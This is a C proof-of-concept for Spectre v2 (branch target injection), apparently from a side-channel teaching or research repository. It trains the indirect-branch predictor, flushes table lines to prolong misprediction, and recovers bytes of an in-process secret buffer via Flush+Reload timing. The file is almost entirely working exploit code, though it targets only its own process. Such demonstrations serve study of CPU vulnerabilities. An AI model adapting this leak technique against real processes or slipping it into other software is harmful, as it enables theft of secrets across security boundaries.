/*
 * spectre.c - Spectre v2 (branch target injection) proof-of-concept.
 *
 * Runs on the local machine only. In-place (same-process) variant of v2:
 *
 *   - The victim calls a function through a bounds-checked table:
 *         if (idx < bound) fn_table[idx](idx);
 *   - Training points fn_table[0] at the leak gadget, so the BTB entry of
 *     the indirect call learns the gadget as its target.
 *   - The table entry is then switched to a harmless function, and the
 *     victim is called with an out-of-bounds index.
 *   - The bounds check is predicted taken and the indirect call is
 *     predicted to go to the gadget, so the CPU speculatively calls
 *     gadget(target), which caches probe_array[secret_buf[target]].
 *
 * The leak is recovered with Flush+Reload, exactly like ../spectre-v1.
 *
 * Build: gcc -O2 -Wall -Wextra -march=native src/spectre.c -o build/spectre
 * Run:   ./build/spectre [trials] [threshold_cycles] [--csv file.csv]
 */
#define _GNU_SOURCE
#include "../../common/spectre.h"

#define DEFAULT_TRIALS 1000

/* Volatile so the compiler cannot fold idx < 1 into idx == 0. Own page, so
 * flushing it cannot evict the secret's cache lines. */
static volatile size_t bound __attribute__((aligned(4096))) = 1;

/* One cache line (4 KiB apart) per possible byte value: 256 * 4096 = 1 MiB. */
static uint8_t probe_array[N_LINES * STRIDE] __attribute__((aligned(4096)));

/* --- The gadget and the victim ---------------------------------------- */

typedef void (*fn_t)(size_t);

/* The leak gadget: a normal function with the same signature as the table
 * entry. The attacker never calls it directly; the CPU reaches it through
 * a mispredicted indirect call. */
__attribute__((noinline))
static void leak_gadget(size_t idx)
{
    sink = probe_array[(unsigned char)secret_buf[idx] * STRIDE];
}

/* Harmless target, installed after training. */
__attribute__((noinline))
static void benign(size_t idx)
{
    sink = (uint8_t)idx;
}

/* Volatile function table, one logical entry (bound == 1). The array is
 * padded to 8 cache lines and the lines are flushed before each attack.
 * Reason: the CPU checks the predicted indirect target against the value
 * the table load returns. If that load hits in cache (out-of-bounds index
 * close to entry 0), the bad jump is detected early and the speculative
 * gadget is squashed. A flushed line makes the load wait for DRAM, which
 * keeps the misprediction alive long enough for the gadget to finish. */
#define FN_TABLE_LINES 8
static fn_t volatile fn_table[FN_TABLE_LINES * 8] __attribute__((aligned(4096)))
    = { leak_gadget };

__attribute__((noinline))
static void victim(size_t idx)
{
    if (idx < bound) {
        fn_table[idx](idx);
    }
}

/* --- One attack attempt ----------------------------------------------- */

static void run_trial(size_t target, struct trial_result *out)
{
    /* 1. Train: entry 0 points at the gadget. Every call trains the
     *    conditional branch (taken) and the BTB entry of the indirect call
     *    at this call site (target = leak_gadget). */
    fn_table[0] = leak_gadget;
    for (int r = 0; r < TRAIN_ROUNDS; r++)
        victim(0);

    /* 2. Switch the entry to a harmless function, then flush the probe
     *    lines, the whole table and `bound`. The table load would now give
     *    `benign` (or 0 past the end); only a stale BTB prediction can
     *    still send speculation to the gadget, and the flushed table lines
     *    keep the bad jump undetected until the gadget has run. */
    fn_table[0] = benign;
    for (int i = 0; i < N_LINES; i++)
        _mm_clflush(&probe_array[i * STRIDE]);
    for (int i = 0; i < FN_TABLE_LINES; i++)
        _mm_clflush((const void *)((const char *)fn_table + (size_t)i * 64));
    _mm_clflush((void *)&bound);
    _mm_mfence();

    /* 3. Attack: out-of-bounds index. The check is predicted taken, and the
     *    indirect call is predicted to go to the gadget with idx still in
     *    the first argument register. */
    victim(target);
    _mm_mfence();

    /* 4. Flush+Reload: find the two fastest cache lines. */
    reload_top2(probe_array, out);
}

/* --- Main ------------------------------------------------------------- */

int main(int argc, char **argv)
{
    struct options opt;
    uint64_t hit, miss;

    parse_options(argc, argv, DEFAULT_TRIALS, &opt);
    pin_cpu0();

    /* Fault in every probe page before we time anything. */
    for (int i = 0; i < N_LINES; i++)
        probe_array[(size_t)i * STRIDE] = 0;

    calibrate_flush(&probe_array[0], &hit, &miss);
    opt.threshold = pick_threshold(opt.threshold, hit, miss);

    size_t len = strlen(secret_buf);
    FILE *csv = open_csv(opt.csv_path);

    printf("Spectre v2 PoC (branch target injection, in-place)\n");
    printf("calibration : cached=%llu cycles, flushed=%llu cycles, threshold=%llu\n",
           (unsigned long long)hit, (unsigned long long)miss,
           (unsigned long long)opt.threshold);
    printf("attacking   : secret_buf[1..%zu], %d trials per byte\n",
           len - 1, opt.trials);
    if (csv != NULL)
        printf("csv         : %s\n", opt.csv_path);
    printf("\n");

    int correct = attack_secret(len, opt.trials, opt.threshold, csv, run_trial);
    if (csv != NULL)
        fclose(csv);

    return (correct == (int)(len - 1)) ? 0 : 1;
}
